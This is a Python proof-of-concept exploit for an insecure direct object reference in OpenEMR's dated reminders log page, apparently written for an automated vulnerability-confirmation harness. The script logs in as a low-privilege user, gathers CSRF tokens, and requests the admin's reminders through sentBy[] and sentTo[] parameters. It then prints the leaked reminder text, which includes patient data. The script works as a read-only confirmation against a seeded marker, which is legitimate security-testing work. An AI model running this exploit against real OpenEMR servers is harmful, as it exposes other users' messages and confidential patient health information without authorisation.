#!/usr/bin/env python3
"""
CVE-2026-33304 - OpenEMR < 8.0.0.2 Dated Reminders Log IDOR (read/confirm only)

interface/main/dated_reminders/dated_reminders_log.php passes the GET arrays sentBy[] and
sentTo[] straight into logRemindersArray() (dr.dr_from_ID / dated_reminders_link.to_id)
with no check that the requesting user is one of those IDs. Any authenticated user can read
other users' dated reminders, including patient names and free-text message content.

Tested as the LOW-PRIV user. Confirm (read-only): querying sentBy[]=1 or sentTo[]=1 (admin)
returns the Stage-0 seeded reminder 'AMNDRREMx7' authored by admin for patient 1001.

Revision note (UNTESTED against the target):
  - The latest failure was only a launch without arguments: argparse exited before any
    request was sent, so it says nothing about the exploit logic. --target and --password
    now fall back to the AMENDER_TARGET and AMENDER_PASSWORD environment variables. If no
    target is supplied either way, the script exits 3 (environment error).
  - The earlier "marker absent" failure is still unexplained. The working hypothesis is a
    rejected CSRF token, so the script tries the log page's own token before the shared one,
    tries both sentBy[] and sentTo[], and prints an excerpt of each non-matching response.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login, get_csrf
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/main/dated_reminders/dated_reminders_log.php"
MARKER = "AMNDRREMx7"
VICTIM_ID = "1"  # admin
REJECT_MARKERS = ("csrfNotVerified", "Authentication Error", "login_screen.php")


def page_token(sess, base):
    """Token from the log page itself; no query string, so its GET handler is not triggered."""
    body = sess.get(base + ENDPOINT, timeout=20, verify=False).text
    for tag in re.findall(r"<input\b[^>]*>", body, re.I | re.S):
        if re.search(r"name=[\"']csrf_token_form[\"']", tag, re.I):
            m = re.search(r"value=[\"']([^\"']+)[\"']", tag, re.I)
            if m:
                return m.group(1)
    return ""


def excerpt(body, limit=300):
    text = re.sub(r"<(script|style)\b.*?</\1\s*>", " ", body, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", text).strip()[:limit]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    target = args.target or os.environ.get("AMENDER_TARGET", "")
    password = args.password or os.environ.get("AMENDER_PASSWORD", "")
    if not target:
        print("[!] Target required via --target or AMENDER_TARGET env var", file=sys.stderr)
        return 3
    if not re.match(r"https?://", target, re.I):
        target = "http://" + target  # AMENDER_TARGET may be a bare host:port

    base = target.rstrip("/")
    sess = session_login(base, args.site, args.user, password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2

    try:
        tokens = []
        for source, tok in (("log page", page_token(sess, base)),
                            ("shared page", get_csrf(sess, base, args.site))):
            if tok and tok not in [t for _, t in tokens]:
                tokens.append((source, tok))
        if not tokens:
            print("[-] Could not obtain CSRF token.")
            return 2

        for source, tok in tokens:
            # Admin's reminders (victim), requested as the low-priv attacker
            for field in ("sentBy[]", "sentTo[]"):
                r = sess.get(base + ENDPOINT,
                             params=[("csrf_token_form", tok), ("sd", ""), ("ed", ""),
                                     (field, VICTIM_ID)],
                             timeout=20, verify=False)
                body = r.text
                if MARKER in body:
                    print("[+] CVE-2026-33304 CONFIRMED - cross-user dated-reminder "
                          "disclosure via %s." % field)
                    print("[+] Low-priv '%s' read admin's reminder + patient data:" % args.user)
                    idx = body.find(MARKER)
                    print("    ..." + body[max(0, idx - 40):idx + 60].replace("\n", " ") + "...")
                    return 0
                state = ("session/CSRF rejected" if any(m in body for m in REJECT_MARKERS)
                         else "marker absent")
                print("[-] %s=%s, token from %s: %s (HTTP %d, %d bytes): %s"
                      % (field, VICTIM_ID, source, state, r.status_code, len(body),
                         excerpt(body)))
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    print("[-] Not confirmed; marker '%s' not returned by any request." % MARKER)
    return 2


if __name__ == "__main__":
    sys.exit(main())
